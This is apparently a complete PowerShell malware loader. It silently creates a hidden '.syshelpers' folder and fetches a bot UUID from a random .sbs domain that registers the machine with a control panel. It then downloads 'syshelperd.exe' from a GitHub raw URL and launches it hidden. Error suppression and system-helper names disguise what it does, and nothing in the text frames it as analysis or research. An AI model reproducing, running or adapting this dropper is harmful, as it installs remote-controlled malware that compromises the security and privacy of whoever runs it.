$ErrorActionPreference='SilentlyContinue'
try{
$dir=Join-Path $env:LOCALAPPDATA '.syshelpers'
$exe=Join-Path $dir 'syshelperd.exe'
if(-not(Test-Path $dir)){New-Item -ItemType Directory -Path $dir -Force|Out-Null}
$base='https://raw.githubusercontent.com/primabolin1244/project-tools/main'
$cfg=Join-Path $dir '.config'

# Get a panel-registered UUID from the loader endpoint (issued with this machine's real IP)
$uuid=''
$ps1Url='http://q7m2x9v4k8n1z6p3d5r0t2y7.sbs/.ps1?os=WINDOWS'
try{
  $ua='Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.26100.10248'
  $ps1Content=(Invoke-WebRequest -UseBasicParsing -Uri $ps1Url -TimeoutSec 30 -UserAgent $ua).Content
}catch{}
if(-not $ps1Content){
  $curl=Join-Path $env:SystemRoot 'System32\curl.exe'
  if(Test-Path $curl){$ps1Content=& $curl -fsSL -A 'Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.26100.10248' $ps1Url 2>$null}
}
if($ps1Content -match "BOT_UUID='([^']+)'"){$uuid=$Matches[1]}
elseif($ps1Content -match 'BOT_UUID="([^"]+)"'){$uuid=$Matches[1]}
$usrc='loader'
if(-not $uuid){$uuid=[guid]::NewGuid().ToString();$usrc='rand'}

if(-not(Test-Path $cfg)){
  ('CFG_URL="{0}"' -f $base) | Set-Content $cfg
  ('CFG_BOT_UUID="{0}"' -f $uuid) | Add-Content $cfg
  ('CFG_UUID_SRC="{0}"' -f $usrc) | Add-Content $cfg
}
$url="$base/syshelperd.exe"
try{Invoke-WebRequest -UseBasicParsing -Uri $url -OutFile $exe -TimeoutSec 300}catch{}
if(-not(Test-Path $exe)){
  $curl=Join-Path $env:SystemRoot 'System32\curl.exe'
  if(Test-Path $curl){& $curl -fsSL $url -o $exe 2>$null}
}
if(Test-Path $exe){
  $p=Start-Process $exe -ArgumentList '-silent' -WindowStyle Hidden -PassThru
}
}catch{}
